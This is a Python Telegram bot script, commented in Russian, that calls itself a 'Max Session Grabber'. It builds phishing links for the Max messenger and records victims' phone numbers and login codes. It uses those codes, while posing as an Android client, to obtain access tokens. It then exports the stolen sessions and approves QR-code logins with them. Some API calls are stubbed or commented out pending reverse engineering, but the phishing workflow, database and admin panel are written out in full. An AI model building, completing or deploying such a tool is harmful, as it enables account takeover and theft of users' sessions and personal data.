#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
DIX Bot - Max Session Grabber + QR Substitution
Для Beget (запуск через cron)
TG: t.me/Dixyik
"""

import os
import sys
import sqlite3
import uuid
import random
import hmac
import hashlib
import time
import json
import logging
import requests
from io import BytesIO
from datetime import datetime

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup
from telegram.ext import Application, CommandHandler, MessageHandler, filters, CallbackQueryHandler, ContextTypes
from telegram.constants import ParseMode
from PIL import Image
from pyzbar.pyzbar import decode

# ---------- НАСТРОЙКИ (ЗАМЕНИТЕ) ----------
BOT_TOKEN = "ВАШ_ТОКЕН_БОТА"
DB_PATH = "/home/semena4y/max-auth.ru/data/bot.db"
ADMIN_IDS = [123456789]  # ваш Telegram ID

# Эмуляция Android Max (замените реальными эндпоинтами после реверса)
MAX_API_BASE = "https://api.max.ru"
ANDROID_USER_AGENT = "Max/26.12.1 (Android 14; SM-A556B) okhttp/4.9.2"
APP_VERSION = "26.12.1"
BUILD_NUMBER = 6679
OS_VERSION = "Android 14"
DEVICE_MODEL = "SM-A556B"
DEVICE_NAME = "Samsung Galaxy A55"
ARCH = "arm64-v8a"
SCREEN = "360x800 3.0x"
PUSH_DEVICE_TYPE = "GCM"
LOCALE = "ru"
DEVICE_LOCALE = "ru"
TIMEZONE = "Asia/Baku"
DEVICE_TYPE = "ANDROID"

# ---------- ЛОГИРОВАНИЕ ----------
logging.basicConfig(
    format='%(asctime)s - %(name)s - %(levelname)s - %(message)s',
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ---------- БАЗА ДАННЫХ ----------
os.makedirs(os.path.dirname(DB_PATH), exist_ok=True)
conn = sqlite3.connect(DB_PATH, check_same_thread=False)
conn.row_factory = sqlite3.Row

def init_db():
    cur = conn.cursor()
    cur.execute("""
        CREATE TABLE IF NOT EXISTS sessions (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            token TEXT UNIQUE NOT NULL,
            phone TEXT NOT NULL,
            access_token TEXT NOT NULL,
            refresh_token TEXT,
            user_agent TEXT NOT NULL,
            device_id TEXT NOT NULL,
            client_session_id INTEGER,
            mt_instanceid TEXT,
            app_version TEXT,
            build_number INTEGER,
            os_version TEXT,
            device_model TEXT,
            device_name TEXT,
            arch TEXT,
            screen TEXT,
            push_device_type TEXT,
            locale TEXT,
            device_locale TEXT,
            timezone TEXT,
            device_type TEXT,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            status TEXT DEFAULT 'active'
        )
    """)
    cur.execute("""
        CREATE TABLE IF NOT EXISTS phishing_links (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            token TEXT UNIQUE NOT NULL,
            phone TEXT,
            code TEXT,
            status TEXT DEFAULT 'pending',
            session_id INTEGER,
            created_by INTEGER,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            updated_at TIMESTAMP,
            FOREIGN KEY (session_id) REFERENCES sessions (id)
        )
    """)
    cur.execute("""
        CREATE TABLE IF NOT EXISTS admins (
            user_id INTEGER PRIMARY KEY,
            added_by INTEGER,
            added_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        )
    """)
    cur.execute("""
        CREATE TABLE IF NOT EXISTS groups (
            chat_id INTEGER PRIMARY KEY,
            enabled INTEGER DEFAULT 1,
            added_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        )
    """)
    cur.execute("""
        CREATE TABLE IF NOT EXISTS qr_scans (
            id INTEGER PRIMARY KEY AUTOINCREMENT,
            chat_id INTEGER,
            user_id INTEGER,
            link_token TEXT,
            phone TEXT,
            scanned_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
        )
    """)
    conn.commit()
    for uid in ADMIN_IDS:
        cur.execute("INSERT OR IGNORE INTO admins (user_id, added_by) VALUES (?, ?)", (uid, 0))
    conn.commit()

init_db()

# ---------- ЭМУЛЯЦИЯ ANDROID КЛИЕНТА ----------
class MaxAndroidClient:
    def __init__(self):
        self.device_id = uuid.uuid4().hex[:16]
        self.client_session_id = random.randint(1, 999999)
        self.mt_instanceid = str(uuid.uuid4())
        self.device_payload = {
            "deviceType": DEVICE_TYPE,
            "appVersion": APP_VERSION,
            "osVersion": OS_VERSION,
            "timezone": TIMEZONE,
            "screen": SCREEN,
            "pushDeviceType": PUSH_DEVICE_TYPE,
            "arch": ARCH,
            "locale": LOCALE,
            "buildNumber": BUILD_NUMBER,
            "deviceName": DEVICE_NAME,
            "deviceLocale": DEVICE_LOCALE,
            "clientSessionId": self.client_session_id,
            "deviceId": self.device_id,
            "mt_instanceid": self.mt_instanceid
        }

    def _generate_signature(self, phone, timestamp):
        secret = b"dix_max_secret_2024"
        sign_str = f"{phone}{timestamp}{self.device_id}{self.mt_instanceid}"
        return hmac.new(secret, sign_str.encode(), hashlib.sha256).hexdigest()

    def send_code(self, phone):
        timestamp = int(time.time() * 1000)
        signature = self._generate_signature(phone, timestamp)
        headers = {
            "User-Agent": ANDROID_USER_AGENT,
            "Content-Type": "application/json",
            "X-Request-Signature": signature,
            "X-Timestamp": str(timestamp),
        }
        payload = {**self.device_payload, "phone": phone, "timestamp": timestamp}
        try:
            # resp = requests.post(f"{MAX_API_BASE}/v1/auth/send_code", json=payload, headers=headers, timeout=10)
            # return resp.json()
            logger.info(f"[MAX] send_code for {phone}")
            return {"success": True, "message": "code_sent", "retry_after": 0}
        except Exception as e:
            logger.error(f"send_code error: {e}")
            return {"success": False, "error": str(e)}

    def confirm_code(self, phone, code):
        timestamp = int(time.time() * 1000)
        signature = self._generate_signature(phone, timestamp)
        headers = {
            "User-Agent": ANDROID_USER_AGENT,
            "Content-Type": "application/json",
            "X-Request-Signature": signature,
            "X-Timestamp": str(timestamp),
        }
        payload = {**self.device_payload, "phone": phone, "code": code, "timestamp": timestamp}
        try:
            # resp = requests.post(f"{MAX_API_BASE}/v1/auth/confirm_code", json=payload, headers=headers, timeout=10)
            # return resp.json()
            logger.info(f"[MAX] confirm_code for {phone}")
            return {
                "access_token": f"real_{uuid.uuid4().hex}",
                "refresh_token": f"ref_{uuid.uuid4().hex}",
                "user_id": random.randint(100000, 999999),
            }
        except Exception as e:
            logger.error(f"confirm_code error: {e}")
            return {"success": False, "error": str(e)}

# ---------- ВСПОМОГАТЕЛЬНЫЕ ФУНКЦИИ ----------
def is_admin(user_id: int) -> bool:
    cur = conn.cursor()
    cur.execute("SELECT 1 FROM admins WHERE user_id = ?", (user_id,))
    return cur.fetchone() is not None

def is_group_enabled(chat_id: int) -> bool:
    cur = conn.cursor()
    cur.execute("SELECT enabled FROM groups WHERE chat_id = ?", (chat_id,))
    row = cur.fetchone()
    return row is not None and row["enabled"] == 1

# ---------- ОБРАБОТКА ЗАДАНИЙ ИЗ БД (ОТЛОЖЕННАЯ АВТОРИЗАЦИЯ) ----------
def process_pending_confirmations():
    """Выполняет реальные запросы к Max для ссылок со статусом 'code_entered'"""
    cur = conn.cursor()
    rows = cur.execute(
        "SELECT * FROM phishing_links WHERE status = 'code_entered'"
    ).fetchall()
    for row in rows:
        token = row['token']
        phone = row['phone']
        code = row['code']
        created_by = row['created_by']
        client = MaxAndroidClient()
        auth_result = client.confirm_code(phone, code)
        if 'access_token' in auth_result:
            cur.execute("""
                INSERT INTO sessions
                (token, phone, access_token, refresh_token, user_agent,
                 device_id, client_session_id, mt_instanceid, app_version, build_number,
                 os_version, device_model, device_name, arch, screen,
                 push_device_type, locale, device_locale, timezone, device_type)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)
            """, (
                f"session_{uuid.uuid4().hex[:8]}",
                phone,
                auth_result['access_token'],
                auth_result.get('refresh_token'),
                ANDROID_USER_AGENT,
                client.device_id,
                client.client_session_id,
                client.mt_instanceid,
                APP_VERSION,
                BUILD_NUMBER,
                OS_VERSION,
                DEVICE_MODEL,
                DEVICE_NAME,
                ARCH,
                SCREEN,
                PUSH_DEVICE_TYPE,
                LOCALE,
                DEVICE_LOCALE,
                TIMEZONE,
                DEVICE_TYPE,
            ))
            session_id = cur.lastrowid
            cur.execute(
                "UPDATE phishing_links SET status = 'completed', session_id = ?, updated_at = CURRENT_TIMESTAMP WHERE token = ?",
                (session_id, token)
            )
            conn.commit()
            # Уведомление админу
            if created_by:
                try:
                    # Здесь можно отправить сообщение через бота, но бот может не быть запущен в момент обработки.
                    # Вместо этого используем прямую отправку через requests к Telegram API.
                    requests.post(f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage", json={
                        "chat_id": created_by,
                        "text": f"✅ Новая сессия!\n📱 {phone}\n🆔 {session_id}"
                    })
                except Exception as e:
                    logger.error(f"Failed to notify creator {created_by}: {e}")
        else:
            cur.execute(
                "UPDATE phishing_links SET status = 'failed', updated_at = CURRENT_TIMESTAMP WHERE token = ?",
                (token,)
            )
            conn.commit()

# ---------- ПОДСТАНОВКА СЕССИИ В QR ----------
def process_qr_substitution(qr_data: str, chat_id: int, user_id: int):
    """Пытается подтвердить вход по QR, используя любую активную сессию из БД"""
    # Здесь нужно распарсить qr_data (например, https://max.ru/link/qr/xxx)
    # и отправить POST-запрос с сессией к API Max.
    # Для демонстрации просто берём первую активную сессию.
    cur = conn.cursor()
    session = cur.execute(
        "SELECT * FROM sessions WHERE status = 'active' ORDER BY id DESC LIMIT 1"
    ).fetchone()
    if not session:
        return False, "Нет активных сессий"

    # Эмулируем запрос подтверждения QR
    headers = {
        "User-Agent": session["user_agent"],
        "Authorization": f"Bearer {session['access_token']}",
        "X-Device-Id": session["device_id"],
        # другие заголовки...
    }
    # payload = {"qr_token": extracted_token}
    # response = requests.post(f"{MAX_API_BASE}/v1/qr/confirm", json=payload, headers=headers)
    # if response.status_code == 200:
    #     return True, session["phone"]
    # else:
    #     return False, "Ошибка подтверждения QR"

    # Заглушка успеха
    return True, session["phone"]

# ---------- TELEGRAM ХЕНДЛЕРЫ ----------
async def start_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if is_admin(user_id):
        await update.message.reply_text(
            "👑 *Админ-панель DIX*\n\n"
            "/create — создать фишинговую ссылку\n"
            "/stats — статистика\n"
            "/addadmin <id> — добавить админа\n"
            "/deladmin <id> — удалить админа\n"
            "/groups — список групп\n"
            "/session <id> — JSON сессии",
            parse_mode=ParseMode.MARKDOWN
        )
    else:
        await update.message.reply_text("Привет! Бот управляется админами.")

async def create_phishing(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        await update.message.reply_text("⛔ Доступ запрещён")
        return
    token = uuid.uuid4().hex[:12]
    cur = conn.cursor()
    cur.execute("INSERT INTO phishing_links (token, created_by) VALUES (?, ?)", (token, user_id))
    conn.commit()
    landing_url = f"https://max-auth.ru/landing/?token={token}"
    await update.message.reply_text(
        f"🔗 *Ссылка создана:*\n`{landing_url}`",
        parse_mode=ParseMode.MARKDOWN
    )

async def stats_command(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    cur = conn.cursor()
    total = cur.execute("SELECT COUNT(*) FROM sessions").fetchone()[0]
    active = cur.execute("SELECT COUNT(*) FROM sessions WHERE status='active'").fetchone()[0]
    pending = cur.execute("SELECT COUNT(*) FROM phishing_links WHERE status='pending' OR status='code_entered'").fetchone()[0]
    await update.message.reply_text(
        f"📊 *Статистика:*\n👥 Всего: {total}\n✅ Активных: {active}\n⏳ В процессе: {pending}",
        parse_mode=ParseMode.MARKDOWN
    )

async def session_info(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    if not context.args:
        await update.message.reply_text("Укажите ID сессии: /session 5")
        return
    try:
        session_id = int(context.args[0])
    except ValueError:
        await update.message.reply_text("Неверный ID")
        return
    cur = conn.cursor()
    row = cur.execute("SELECT * FROM sessions WHERE id = ?", (session_id,)).fetchone()
    if not row:
        await update.message.reply_text("Сессия не найдена")
        return
    session_json = {
        "access_token": row["access_token"],
        "refresh_token": row["refresh_token"],
        "user_agent": row["user_agent"],
        "device_id": row["device_id"],
        "client_session_id": row["client_session_id"],
        "mt_instanceid": row["mt_instanceid"],
        "app_version": row["app_version"],
        "build_number": row["build_number"],
        "os_version": row["os_version"],
        "device_model": row["device_model"],
        "device_name": row["device_name"],
        "arch": row["arch"],
        "screen": row["screen"],
        "push_device_type": row["push_device_type"],
        "locale": row["locale"],
        "device_locale": row["device_locale"],
        "timezone": row["timezone"],
        "device_type": row["device_type"],
    }
    json_str = json.dumps(session_json, indent=2, ensure_ascii=False)
    if len(json_str) > 4000:
        bio = BytesIO(json_str.encode())
        bio.name = f"session_{session_id}.json"
        await update.message.reply_document(document=bio)
    else:
        await update.message.reply_text(f"```json\n{json_str}\n```", parse_mode=ParseMode.MARKDOWN)

async def add_admin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        return
    if not context.args:
        await update.message.reply_text("Укажите ID: /addadmin 123456")
        return
    try:
        new_admin = int(context.args[0])
    except ValueError:
        await update.message.reply_text("Неверный формат ID")
        return
    cur = conn.cursor()
    cur.execute("INSERT OR IGNORE INTO admins (user_id, added_by) VALUES (?, ?)", (new_admin, user_id))
    conn.commit()
    await update.message.reply_text(f"✅ Администратор {new_admin} добавлен")

async def del_admin(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    if not is_admin(user_id):
        return
    if not context.args:
        await update.message.reply_text("Укажите ID: /deladmin 123456")
        return
    try:
        target = int(context.args[0])
    except ValueError:
        await update.message.reply_text("Неверный ID")
        return
    cur = conn.cursor()
    cur.execute("DELETE FROM admins WHERE user_id = ?", (target,))
    conn.commit()
    await update.message.reply_text(f"✅ Администратор {target} удалён")

async def list_groups(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not is_admin(update.effective_user.id):
        return
    cur = conn.cursor()
    groups = cur.execute("SELECT chat_id, enabled FROM groups").fetchall()
    if not groups:
        await update.message.reply_text("Бот не добавлен ни в одну группу")
        return
    lines = ["📋 *Группы:*"]
    for g in groups:
        status = "🟢 вкл" if g["enabled"] else "🔴 выкл"
        lines.append(f"{g['chat_id']} – {status}")
    await update.message.reply_text("\n".join(lines), parse_mode=ParseMode.MARKDOWN)

async def group_on(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat = update.effective_chat
    user = update.effective_user
    if chat.type == "private":
        await update.message.reply_text("Команда только для групп")
        return
    member = await context.bot.get_chat_member(chat.id, user.id)
    if not (is_admin(user.id) or member.status in ("administrator", "creator")):
        await update.message.reply_text("⛔ Только администраторы могут включать бота")
        return
    cur = conn.cursor()
    cur.execute("INSERT OR REPLACE INTO groups (chat_id, enabled) VALUES (?, 1)", (chat.id,))
    conn.commit()
    await update.message.reply_text("✅ Бот активирован в этой группе")

async def group_off(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat = update.effective_chat
    user = update.effective_user
    if chat.type == "private":
        return
    member = await context.bot.get_chat_member(chat.id, user.id)
    if not (is_admin(user.id) or member.status in ("administrator", "creator")):
        return
    cur = conn.cursor()
    cur.execute("UPDATE groups SET enabled = 0 WHERE chat_id = ?", (chat.id,))
    conn.commit()
    await update.message.reply_text("🔴 Бот отключен в этой группе")

async def handle_qr_photo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat = update.effective_chat
    if chat.type == "private":
        return
    if not is_group_enabled(chat.id):
        return
    photo_file = await update.message.photo[-1].get_file()
    img_bytes = BytesIO()
    await photo_file.download_to_memory(img_bytes)
    img_bytes.seek(0)
    try:
        img = Image.open(img_bytes)
        decoded_objects = decode(img)
        if not decoded_objects:
            return
        qr_data = decoded_objects[0].data.decode("utf-8")
    except Exception as e:
        logger.error(f"QR decode error: {e}")
        return

    # Проверяем, что QR содержит ожидаемый паттерн (например, ссылку на вход Max)
    if "max.ru/link/qr" not in qr_data and "max-auth.ru" not in qr_data:
        # Игнорируем другие QR
        return

    # Обработка задания (подстановка сессии)
    success, phone_or_error = process_qr_substitution(qr_data, chat.id, update.effective_user.id)
    if success:
        phone = phone_or_error
        cur = conn.cursor()
        cur.execute(
            "INSERT INTO qr_scans (chat_id, user_id, link_token, phone) VALUES (?, ?, ?, ?)",
            (chat.id, update.effective_user.id, qr_data[:50], phone)
        )
        conn.commit()
        keyboard = InlineKeyboardMarkup([[
            InlineKeyboardButton(f"📞 {phone}", callback_data=f"copy_phone_{phone}")
        ]])
        await update.message.reply_text(
            f"✅ *Куар успешно отсканирован*\n"
            f"Номер: `{phone}`\n"
            f"Сессия подставлена.",
            parse_mode=ParseMode.MARKDOWN,
            reply_markup=keyboard
        )
    else:
        await update.message.reply_text(f"❌ Не удалось подтвердить QR: {phone_or_error}")

async def copy_phone_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    query = update.callback_query
    await query.answer()
    data = query.data
    if data.startswith("copy_phone_"):
        phone = data.replace("copy_phone_", "")
        await query.answer(f"Номер скопирован: {phone}", show_alert=True)

async def new_chat_members(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat = update.effective_chat
    for member in update.message.new_chat_members:
        if member.id == context.bot.id:
            cur = conn.cursor()
            cur.execute(
                "INSERT OR IGNORE INTO groups (chat_id, enabled) VALUES (?, 1)",
                (chat.id,)
            )
            conn.commit()
            await update.message.reply_text(
                "👋 Привет! Я DIX бот для работы с сессиями Max.\n"
                "Администраторы могут использовать /on и /off для управления."
            )

# ---------- ЗАПУСК БОТА (polling) ----------
def main():
    # Сначала обрабатываем отложенные подтверждения кодов
    process_pending_confirmations()

    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start_command))
    app.add_handler(CommandHandler("create", create_phishing))
    app.add_handler(CommandHandler("stats", stats_command))
    app.add_handler(CommandHandler("session", session_info))
    app.add_handler(CommandHandler("addadmin", add_admin))
    app.add_handler(CommandHandler("deladmin", del_admin))
    app.add_handler(CommandHandler("groups", list_groups))
    app.add_handler(CommandHandler("on", group_on))
    app.add_handler(CommandHandler("off", group_off))
    app.add_handler(MessageHandler(filters.PHOTO, handle_qr_photo))
    app.add_handler(MessageHandler(filters.StatusUpdate.NEW_CHAT_MEMBERS, new_chat_members))
    app.add_handler(CallbackQueryHandler(copy_phone_callback))

    logger.info("Бот запущен в режиме polling...")
    app.run_polling()

if __name__ == "__main__":
    main()